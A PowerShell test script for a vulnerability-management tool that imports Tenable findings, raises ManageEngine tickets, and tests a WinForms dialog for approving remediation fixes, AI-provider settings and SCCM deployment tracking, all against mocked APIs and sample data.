Check 'ManageEngine: request sent with the API key, group and subject' ($tk.Id -eq '4711' -and $script:SdpCall.Uri -eq 'https://sdp.example.local:8080/api/v3/requests' -and $script:SdpCall.Headers.authtoken -eq 'TEST-KEY-123' -and $tb.request.group.name -eq 'Windows' -and $tb.request.subject -like 'Vulnerability 166555*') ($script:SdpCall | Out-String)
Save-VulnTicket '166555' $tk.Id $tk.Url | Out-Null
Check 'ticket number kept per vulnerability' ((Get-VulnTickets)['166555'].Id -eq '4711')
Remove-VulnSecret 'sdp-key'
$origApi = ${function:Invoke-TenableApi}
function Invoke-TenableApi([string]$Method, [string]$Uri, $Body = $null, [int]$TimeoutSec = 120) {
    if ($Uri -match '/vulns/export$') { $script:TioBody = $Body; return [pscustomobject]@{ export_uuid = 'u-1' } }
    if ($Uri -match '/status$') { return [pscustomobject]@{ status = 'FINISHED'; chunks_available = @(1) } }
    if ($Uri -match '/chunks/1$') { return @([pscustomobject]@{ severity = 'high'; port = [pscustomobject]@{ port = 445; protocol = 'tcp' }; asset = [pscustomobject]@{ ipv4 = '10.9.9.9'; fqdn = @('srv-x.contoso.local'); netbios_name = 'SRV-X' }
        plugin = [pscustomobject]@{ id = 166555; name = 'WinVerifyTrust Signature Validation CVE-2013-3900 Mitigation (EnableCertPaddingCheck)'; cve = @('CVE-2013-3900'); cvss3_base_score = 7.4; synopsis = 's'; description = 'd'; solution = 'Set the value.'; see_also = @('https://msrc.microsoft.com/x') } }) }
    throw "unexpected $Uri"
}
$script:TenableNoWait = $true
$ti = Import-TenableFromApi (Join-Path $tmp 'tio.csv')
$tr = Import-TenableReport $ti.File
$th = @(Import-VulnHostList $ti.File)
Check 'Tenable.io import: export, chunks, a CSV the window reads with hosts' ($ti.Findings -eq 1 -and $tr.Vulnerabilities[0].PluginId -eq '166555' -and $th[0].IP -eq '10.9.9.9' -and @($script:TioBody.filters.state) -contains 'OPEN') ($th | Out-String)
Set-Item function:Invoke-TenableApi $origApi
Check 'maintenance window text' ((Format-VulnMw ([pscustomobject]@{ Found = $true; Windows = @() })) -match 'No maintenance window' -and (Format-VulnMw ([pscustomobject]@{ Found = $true; Windows = @([pscustomobject]@{ Type = 1; Description = 'Occurs every Sunday 02:00'; Collection = 'MW Sun' }) })) -match 'Sunday' -and (Format-VulnMw ([pscustomobject]@{ Found = $false })) -match 'Not found')
Set-Item function:Get-NotifySettings $origNotify

# 10. The window.
. (Join-Path $root 'PatchingCore.ps1'); . (Join-Path $root 'SccmCore.ps1')   # real functions again
$script:VulnStatePath = Join-Path $tmp 'vulnerabilities.json'; $script:VulnRunsPath = Join-Path $tmp 'remediation.json'
Remove-Item -LiteralPath $script:VulnStatePath -ErrorAction SilentlyContinue
Add-Type -AssemblyName System.Windows.Forms, System.Drawing
[System.Windows.Forms.Application]::EnableVisualStyles()
# An error in a click or selection handler must fail the test, not open the WinForms error box (that hangs the run).
try { [System.Windows.Forms.Application]::SetUnhandledExceptionMode([System.Windows.Forms.UnhandledExceptionMode]::CatchException) } catch { }
[System.Windows.Forms.Application]::add_ThreadException({ param($s, $e) Check "no error in the window ($($e.Exception.Message))" $false ($e.Exception.ToString()) })
$host1 = New-Object Windows.Forms.Form -Property @{ Size = New-Object Drawing.Size(1100, 900); StartPosition = 'Manual'; Location = New-Object Drawing.Point(-3000, 0); ShowInTaskbar = $false }
$tabs = New-Object Windows.Forms.TabControl -Property @{ Dock = 'Fill' }
$page = New-Object Windows.Forms.TabPage -Property @{ Text = 'SCCM' }
$tabs.TabPages.Add($page); $host1.Controls.Add($tabs)
function Save-Shot($ctl, [string]$name) {
    $bmp = New-Object Drawing.Bitmap($ctl.Width, $ctl.Height)
    $ctl.DrawToBitmap($bmp, (New-Object Drawing.Rectangle(0, 0, $ctl.Width, $ctl.Height)))
    $p = Join-Path $out $name; $bmp.Save($p, [Drawing.Imaging.ImageFormat]::Png); $bmp.Dispose()
    Say "screenshot $p"
}
try {
    . (Join-Path $root 'SccmPublisher-GUI.ps1') -HostPage $page
    $script:VulnStatePath = Join-Path $tmp 'vulnerabilities.json'; $script:VulnRunsPath = Join-Path $tmp 'remediation.json'
    $script:ClaudeKeyPath = Join-Path $tmp 'claude-api.key'; $script:ClaudeSettingsPath = Join-Path $tmp 'claude-api.json'
    $script:VulnLibraryPath = Join-Path $tmp 'fix-library-gui'; $script:AiSettingsPath = Join-Path $tmp 'ai-settings.json'
    $script:VulnScansDir = Join-Path $tmp 'scans'; $script:VulnExceptionsPath = Join-Path $tmp 'vuln-exceptions.json'
    $script:VulnSettingsPath = Join-Path $tmp 'vuln-settings.json'; $script:VulnTicketsPath = Join-Path $tmp 'vuln-tickets.json'
    Remove-Item -LiteralPath $script:AiSettingsPath, $script:ClaudeSettingsPath -ErrorAction SilentlyContinue
    Check 'Vulnerabilities button is on the tab' ($btnVuln.Parent -eq $form -and $btnVuln.Text -eq 'Vulnerabilities (Tenable)...')
    $row = @($script:ExtraButtons | Sort-Object Left)
    $overlap = @(for ($i = 1; $i -lt $row.Count; $i++) { if ($row[$i].Left -lt $row[$i - 1].Right) { $row[$i].Text } })
    Check 'buttons on the row do not overlap' (-not $overlap -and $lblExtra.Left -ge $row[-1].Right) ($overlap -join ', ')
    $host1.Show(); [Windows.Forms.Application]::DoEvents()
    Save-Shot $host1 'tenable-sccm-tab.png'
    $script:Lists = [pscustomobject]@{ Collections = @('All Systems', 'All Servers', 'Pilot - IT Devices'); Apps = @('Mozilla Firefox 146.0', 'VMware Tools 13.0.5'); DPGroups = @('All DPs') }
    $script:VulnNoConfirm = $true; $script:VulnNoNetwork = $true
    $script:DialogProbe = {
        param($dlg, $name)
        if ($name -eq 'aisettings') {
            $dlg.StartPosition = 'Manual'; $dlg.Location = New-Object Drawing.Point(-3000, 0); $dlg.Show(); [Windows.Forms.Application]::DoEvents()
            $D = $script:AiDlg
            Check 'AI settings: 6 providers, Claude first with its models' ($D.Prov.Items.Count -eq 6 -and $D.Current -eq 'Claude' -and $D.Model.Items.Count -eq 3 -and $D.Model.Text -eq 'claude-opus-5-5') "$($D.Prov.Items.Count) $($D.Current) $($D.Model.Text)"
            $D.Prov.SelectedIndex = 1; [Windows.Forms.Application]::DoEvents()
            Check 'AI settings: ChatGPT shows its own model and key box' ($D.Current -eq 'OpenAI' -and $D.Model.Text -eq $script:AiProviders.OpenAI.Models[0] -and $D.Key.Visible)
            Save-Shot $dlg 'tenable-ai-settings.png'
            $D.Prov.SelectedIndex = 3; [Windows.Forms.Application]::DoEvents()
            Check 'AI settings: Ollama needs no key (address box instead)' ($D.Current -eq 'Ollama' -and -not $D.Key.Visible -and $D.Url.Visible -and $D.Url.Text -eq 'http://localhost:11434')
            Save-Shot $dlg 'tenable-ai-ollama.png'
            Check 'AI settings: search order shown (free sources on, 4 free AI on, Claude API)' ($D.Free.Checked -and @($D.FreeAi.Values | Where-Object Checked).Count -eq 4 -and $D.PaidKeys[$D.Paid.SelectedIndex] -eq 'Claude' -and [string]$D.Engine.SelectedItem -eq 'DuckDuckGo')
            $D.Prov.SelectedIndex = 4; [Windows.Forms.Application]::DoEvents()
            Check 'AI settings: OpenRouter has a key box and its free model' ($D.Current -eq 'OpenRouter' -and $D.Key.Visible -and $D.Model.Text -eq 'openrouter/free' -and -not $D.Web.Enabled)
            $ctl = @($dlg.Controls) + @($dlg.Controls | ForEach-Object { $_.Controls })
            $outside = @($ctl | Where-Object { $_.Visible -and $_.Parent -and $_.Right -gt $_.Parent.ClientSize.Width } | ForEach-Object Text)
            Check 'AI settings: everything fits in the window' (-not $outside) ($outside -join ', ')
            Save-Shot $dlg 'tenable-ai-order.png'
            $dlg.Close(); $dlg.Dispose(); return
        }
        $T = $script:VulnDlg
        $dlg.StartPosition = 'Manual'; $dlg.Location = New-Object Drawing.Point(-3000, 0)
        $dlg.Show(); [Windows.Forms.Application]::DoEvents()
        & $script:VulnLoadReport (Join-Path $data 'tenable-sample.csv'); [Windows.Forms.Application]::DoEvents()
        Check 'dialog: 9 vulnerabilities listed' ($T.Lv.Items.Count -eq 9) "got $($T.Lv.Items.Count)"
        # risk: KEV + EPSS (simulated) -> exploited first, column filled, filter
        & $script:VulnApplyRisk ([pscustomobject]@{ Risk = @{ '187901' = [pscustomobject]@{ Kev = $true; KevDue = '2024-01-29'; KevAction = 'Apply updates per vendor instructions.'; Ransomware = $true; Epss = 0.42 }; '57608' = [pscustomobject]@{ Kev = $false; KevDue = ''; KevAction = ''; Ransomware = $false; Epss = 0.01 } }; Errors = @() }) ''
        Check 'risk: exploited vulnerability listed first with KEV and EPSS' ($T.Lv.Items[0].Text -eq '187901' -and $T.Lv.Items[0].SubItems[5].Text -eq 'YES, ransomware' -and $T.Lv.Items[0].SubItems[6].Text -eq '42%' -and $T.File.Text -match '1 exploited') "$($T.Lv.Items[0].Text) $($T.Lv.Items[0].SubItems[5].Text) $($T.Lv.Items[0].SubItems[6].Text) / $($T.File.Text)"
        $T.FStat.SelectedItem = 'Exploited (CISA KEV)'; [Windows.Forms.Application]::DoEvents()
        Check 'filter: exploited only = 1 row' ($T.Lv.Items.Count -eq 1) "got $($T.Lv.Items.Count)"
        $T.FStat.SelectedItem = 'All'; $T.FSev.SelectedItem = 'Critical'; [Windows.Forms.Application]::DoEvents()
        Check 'filter: severity Critical' (@($T.Lv.Items | Where-Object { $_.SubItems[2].Text -ne 'Critical' }).Count -eq 0 -and $T.Lv.Items.Count -ge 1)
        $T.FSev.SelectedItem = 'All'; [Windows.Forms.Application]::DoEvents()
        $T.FStat.SelectedItem = 'Overdue (SLA)'; [Windows.Forms.Application]::DoEvents()
        Check 'tab 1: SLA due column, Overdue filter' ($T.Lv.Columns.Count -eq 13 -and $T.Lv.Items.Count -ge 1 -and $T.Lv.Items[0].SubItems[12].Text -match 'late') "got $($T.Lv.Items.Count) / $(if ($T.Lv.Items.Count) { $T.Lv.Items[0].SubItems[12].Text })"
        $T.FStat.SelectedItem = 'All'; [Windows.Forms.Application]::DoEvents()
        Check 'filter: Fix from lists the sources' ($T.FSrc.Items.Count -ge 3 -and @($T.FSrc.Items) -contains 'Built-in template') (@($T.FSrc.Items) -join ', ')
        $T.GroupFix.Checked = $true; [Windows.Forms.Application]::DoEvents()
        $sum = (@($T.Lv.Items | ForEach-Object { if ($_.Text -match '^(\d+) plugins$') { [int]$Matches[1] } else { 1 } }) | Measure-Object -Sum).Sum
        Check 'group by fix: every vulnerability is in one row' ($sum -eq 9) "sum $sum"
        $T.GroupFix.Checked = $false; [Windows.Forms.Application]::DoEvents()
        $panels = @($T.Import.Parent, $T.Search.Parent, $T.FindFix.Parent, $T.Check.Parent, $T.Approve.Parent)
        $cut = @(foreach ($pn in $panels) { foreach ($c in $pn.Controls) { if ($c -is [Windows.Forms.Button] -and $c.Visible -and $c.Width -lt $c.PreferredSize.Width) { $c.Text } } })
        $off = @(foreach ($pn in $panels) { foreach ($c in $pn.Controls) { if ($c.Visible -and $c.Right -gt $pn.ClientSize.Width) { $c.Text } } })
        Check 'dialog: tab 1 buttons show their whole text and fit in their rows' (-not $cut -and -not $off -and $T.Check.Parent.Right -le $T.Approve.Parent.Left) "cut: $($cut -join ', ') / outside: $($off -join ', ')"
        $smb = @($T.Lv.Items | Where-Object { $_.Text -eq '57608' })[0]
        $T.Lv.SelectedItems.Clear(); $smb.Selected = $true; [Windows.Forms.Application]::DoEvents()
        Check 'dialog: detection and fix scripts shown' ($T.Detect.Text -match 'RequireSecuritySignature' -and $T.Fix.Text -match 'Set-RegValue' -and $T.Approve.Enabled)
        $T.TestHere.PerformClick(); [Windows.Forms.Application]::DoEvents()
        Check "dialog: Test detection on this PC ($($T.Note.Text))" ($T.Note.Text -match 'exit [01] =')
        Save-Shot $dlg 'tenable-1-fixes.png'
        $T.Approve.PerformClick(); [Windows.Forms.Application]::DoEvents()
        $smb = @($T.Lv.Items | Where-Object { $_.Text -eq '57608' })[0]   # the list is rebuilt after approval
        Check 'dialog: approval saved' ((Read-VulnState)['57608'].Status -eq 'Approved' -and $smb.SubItems[10].Text -eq 'Approved')
        Check 'dialog: rollback script shown and saved with the approval' ($T.RollPage.Text -match 'undo' -and ((Read-VulnState)['57608'].Fix.Rollback -match 'Restore-RegBackup')) $T.RollPage.Text
        $T.Lv.SelectedItems.Clear(); $smb.Selected = $true; [Windows.Forms.Application]::DoEvents()
        $T.LibMenu.Items[0].PerformClick(); [Windows.Forms.Application]::DoEvents()
        Check 'dialog: approved fix saved to the fix library' ((Test-Path (Join-Path $script:VulnLibraryPath 'plugin-57608.json')) -and $T.Note.Text -match 'Saved to your fix library') $T.Note.Text
        Check 'dialog: copy prompt menu has ChatGPT, Gemini, Claude, Copilot and copy only' ($T.PromptMenu.Items.Count -eq 6 -and $T.PromptMenu.Items[0].Text -eq 'Copy and open ChatGPT') (($T.PromptMenu.Items | ForEach-Object Text) -join ', ')
        Check 'dialog: fix library menu has 4 entries' ($T.LibMenu.Items.Count -eq 4)
        & $script:VulnCopyPrompt ''
        if ($T.Note.Text -match 'clipboard is busy') { Say 'NOTE  clipboard held by another program on this PC: the prompt window fallback was used (not a failure)' }
        else { Check 'dialog: Copy only puts the prompt on the clipboard (no IPs)' ([Windows.Forms.Clipboard]::GetText() -match 'SMB Signing' -and [Windows.Forms.Clipboard]::GetText() -notmatch '10\.1\.1\.') }
        $tom = @($T.Lv.Items | Where-Object { $_.Text -eq '200001' })[0]; $T.Lv.SelectedItems.Clear(); $tom.Selected = $true; [Windows.Forms.Application]::DoEvents()
        Check 'dialog: app upgrade without a package shows read-only fix' ($T.Fix.ReadOnly)
        $man = @($T.Lv.Items | Where-Object { $_.Text -eq '99999' })[0]; $T.Lv.SelectedItems.Clear(); $man.Selected = $true; [Windows.Forms.Application]::DoEvents()
        $clipOk = $true; try { [Windows.Forms.Clipboard]::SetDataObject($answer, $true, 10, 100) } catch { $clipOk = $false }
        if ($clipOk) {
            $T.Paste.PerformClick(); [Windows.Forms.Application]::DoEvents()
            Check 'dialog: pasted answer fills the scripts' ($T.Detect.Text -match 'exit 1' -and $T.Fix.Text -match 'Set-ItemProperty')
            $T.Approve.PerformClick(); [Windows.Forms.Application]::DoEvents()
            Check 'dialog: pasted fix approved as a script from the AI chat' ((Read-VulnState)['99999'].Fix.Source -eq 'AI chat (pasted)' -and (Read-VulnState)['99999'].Fix.Type -eq 'Script')
        } else { Say 'NOTE  clipboard held by another program on this PC: paste checks not run here (they run on GitHub)' }
        & $script:VulnApplyAi '200001' $aiFix; & $script:VulnFillA
        $tom = @($T.Lv.Items | Where-Object { $_.Text -eq '200001' })[0]; $T.Lv.SelectedItems.Clear(); $tom.Selected = $true; [Windows.Forms.Application]::DoEvents()
        Check 'dialog: Claude fix shown for review (editable, Needs review)' (-not $T.Fix.ReadOnly -and $T.Fix.Text -match 'Set-ItemProperty' -and $T.Action.Text -match 'Claude' -and $tom.SubItems[9].Text -eq 'Needs review' -and $tom.SubItems[8].Text -eq 'Claude (API)' -and $T.Sources.Text -match 'vendor.example.com')
        $T.Lv.SelectedItems.Clear(); foreach ($x in @($T.Lv.Items | Select-Object -First 3)) { $x.Selected = $true }; [Windows.Forms.Application]::DoEvents()
        Check 'dialog: Find fix counts the selected rows' ($T.FindFix.Text -eq 'Find fix for 3 (free sources first)') $T.FindFix.Text
        $T.Lv.SelectedItems.Clear(); $tom.Selected = $true; [Windows.Forms.Application]::DoEvents()
        Save-Shot $dlg 'tenable-1b-claude.png'
        $T.Tabs.SelectedIndex = 1; [Windows.Forms.Application]::DoEvents()
        & $script:VulnLoadHosts (Join-Path $data 'hosts-sample.xlsx')
        Check 'dialog: 9 vulnerability groups from the IP list' ($T.Groups.Items.Count -eq 9) "got $($T.Groups.Items.Count)"
        $T.Matched = @(Resolve-VulnHosts $T.HostRows $devices); & $script:VulnFillB
        $g = @($T.Groups.Items | Where-Object { $_.Text -eq '57608' })[0]
        Check 'dialog: SMB group has 3 in SCCM, 1 not found' ($g.SubItems[4].Text -eq '3' -and $g.SubItems[5].Text -eq '1') "got $($g.SubItems[4].Text) / $($g.SubItems[5].Text)"
        $tls = @($T.Groups.Items | Where-Object { $_.Text -eq '104743' })[0]
        $tls.Checked = $true; [Windows.Forms.Application]::DoEvents()
        Check 'dialog: an unapproved vulnerability cannot be ticked' (-not $tls.Checked)
        $g.Checked = $true; $g.Selected = $true; [Windows.Forms.Application]::DoEvents()
        Check 'dialog: approved one ticked, Deploy enabled, servers listed' ($g.Checked -and $T.Deploy.Enabled -and $T.Hosts.Items.Count -eq 4)
        Save-Shot $dlg 'tenable-2-remediate.png'
        & $script:VulnFillC @(
            [pscustomobject]@{ PluginId = '57608'; Vulnerability = 'SMB Signing not required'; Server = 'SRV-FILE-01'; IP = '10.1.1.20'; Before = 'Affected (Tenable)'; After = 'Fixed'; Error = ''; Collection = 'VULN-57608 SMB Signing not required - 2026-12-02 0100' }
            [pscustomobject]@{ PluginId = '57608'; Vulnerability = 'SMB Signing not required'; Server = 'SRV-SQL-01'; IP = '10.1.1.21'; Before = 'Affected (Tenable)'; After = 'Failed'; Error = '0x87D00324'; Collection = 'VULN-57608 SMB Signing not required - 2026-12-02 0100' }
            [pscustomobject]@{ PluginId = '57608'; Vulnerability = 'SMB Signing not required'; Server = 'SRV-APP-07'; IP = '10.1.1.22'; Before = 'Affected (Tenable)'; After = 'Waiting (after pilot)'; Error = ''; Collection = 'VULN-57608 SMB Signing not required - 2026-12-02 0100' }
            [pscustomobject]@{ PluginId = '99999'; Vulnerability = 'Some Vendor Appliance Misconfiguration'; Server = 'SRV-WEB-02'; IP = '10.1.1.23'; Before = 'Affected (Tenable)'; After = 'In progress'; Error = ''; Collection = 'VULN-99999 Some Vendor Appliance Misconfiguration - 2026-12-02 0100' })
        $T.Tabs.SelectedIndex = 2; [Windows.Forms.Application]::DoEvents()
        Check 'dialog: before/after summary' ($T.Summary.Text -match '1 fixed, 1 failed, 1 waiting' -and $T.Promote.Enabled) $T.Summary.Text
        Save-Shot $dlg 'tenable-3-results.png'
        # tab 4: the imports above were recorded as scans; compare, SLA, exception, settings
        $T.Tabs.SelectedIndex = 3; [Windows.Forms.Application]::DoEvents()
        Check 'tab 4: imports recorded as scans, newest compared' ($T.NewScan.Items.Count -ge 4 -and $T.Trk.Items.Count -gt 0 -and $T.TrackSum.Text -match '->') "$($T.NewScan.Items.Count) scans / $($T.TrackSum.Text)"
        $T.OldScan.SelectedIndex = 0; $T.NewScan.SelectedIndex = 1; & $script:VulnCompare; [Windows.Forms.Application]::DoEvents()
        $fx4 = @($T.Trk.Items | Where-Object { $_.SubItems[4].Text -eq 'Fixed' }).Count
        $T.FTrack.SelectedItem = 'Overdue (SLA)'; [Windows.Forms.Application]::DoEvents()
        Check 'tab 4: fixed rows and overdue filter' ($fx4 -eq 2 -and $T.Trk.Items.Count -ge 1 -and @($T.Trk.Items | Where-Object { $_.SubItems[7].Text -notmatch 'late' }).Count -eq 0) "fixed $fx4, overdue $($T.Trk.Items.Count)"
        $sql = @($T.Trk.Items | Where-Object { $_.SubItems[3].Text -match '10\.1\.1\.21' })[0]
        Check 'tab 4: owner team shown' ($sql -and $sql.SubItems[8].Text -eq 'SQL team')
        $T.FTrack.SelectedItem = 'All'; [Windows.Forms.Application]::DoEvents()
        $null = Add-VulnException '104743' 'TLS 1.0' 'Old SQL clients need TLS 1.0 until the upgrade' 'CISO' (Get-Date).AddDays(30); & $script:VulnCompare
        $T.FTrack.SelectedItem = 'Accepted risk (exception)'; [Windows.Forms.Application]::DoEvents()
        Check 'tab 4: exception listed, SLA stopped' ($T.Trk.Items.Count -ge 1 -and @($T.Trk.Items | Where-Object { $_.Text -ne '104743' -or $_.SubItems[9].Text -notmatch 'until' }).Count -eq 0) "got $($T.Trk.Items.Count)"
        $T.Trk.Items[0].Selected = $true; [Windows.Forms.Application]::DoEvents()
        Save-Shot $dlg 'tenable-4-track.png'
        Check 'tab 4: revoke enabled for it' ($T.Revoke.Enabled -and $T.Except.Enabled -and $T.Ticket.Enabled)
        $T.Revoke.PerformClick(); [Windows.Forms.Application]::DoEvents()
        Check 'tab 4: revoked' (-not (Get-VulnActiveException '104743') -and $T.Trk.Items.Count -eq 0)
        $T.FTrack.SelectedItem = 'All'
        $cut4 = @(@($T.Except, $T.Revoke, $T.Ticket, $T.Rescan, $T.ExportD, $T.Report, $T.SlaNow, $T.VSettings) | Where-Object { $_.Right -gt $_.Parent.ClientSize.Width -or $_.PreferredSize.Width -gt $_.Width } | ForEach-Object Text)
        Check 'tab 4: buttons show their whole text and fit' (-not $cut4) ($cut4 -join ', ')
        $script:VulnSettingsHook = { param($W) $W.F.Add_Shown({ $w = $script:VulnSetDlg; $w.SlaHigh.Value = 20; [void]$w.Grid.Rows.Add('Web team', 'web@example.com', '10.1.1.23'); [Windows.Forms.Application]::DoEvents(); Save-Shot $w.F 'tenable-settings.png'; $w.Tabs.SelectedIndex = 3; [Windows.Forms.Application]::DoEvents(); Save-Shot $w.F 'tenable-settings-tickets.png'; $w.Save.PerformClick() }) }
        $saved = Show-VulnSettingsDialog $dlg
        $script:VulnSettingsHook = $null
        $vs4 = Get-VulnSettings
        Check 'settings dialog: SLA and owners saved' ($saved -and $vs4.Sla.High -eq 20 -and @($vs4.Owners).Count -eq 2 -and $vs4.Ticket.Url -eq 'https://sdp.example.local:8080') "$saved $($vs4.Sla.High) $(@($vs4.Owners).Count)"
        $T.Tabs.SelectedIndex = 1; $g.Selected = $true; & $script:VulnShowHosts; [Windows.Forms.Application]::DoEvents()
        Check 'tab 2: owner column filled' ($T.Hosts.Columns.Count -eq 7 -and @($T.Hosts.Items | Where-Object { $_.SubItems[5].Text -eq 'SQL team' }).Count -ge 1)
        $dlg.Close(); $dlg.Dispose()
    }
    Show-VulnerabilitiesDialog
    Show-AiSettingsDialog
} catch {
    $script:fail++; Say "FAIL  GUI: $($_.Exception.Message) at $($_.InvocationInfo.ScriptName):$($_.InvocationInfo.ScriptLineNumber)"
} finally { try { $host1.Close() } catch { } }

} catch {
    $script:fail++; Say "FAIL  stopped: $($_.Exception.Message) at $($_.InvocationInfo.ScriptName):$($_.InvocationInfo.ScriptLineNumber)"
} finally {
    Remove-Item -LiteralPath 'HKCU:\SOFTWARE\CPT-Test' -Recurse -Force -ErrorAction SilentlyContinue
    Remove-Item -LiteralPath $tmp -Recurse -Force -ErrorAction SilentlyContinue
}
Say ''
Say $(if ($fail) { "RESULT: $fail check(s) failed" } else { 'RESULT: all checks passed' })
$log | Set-Content -LiteralPath (Join-Path $out 'tenable-results.txt') -Encoding UTF8
exit [int]($fail -gt 0)
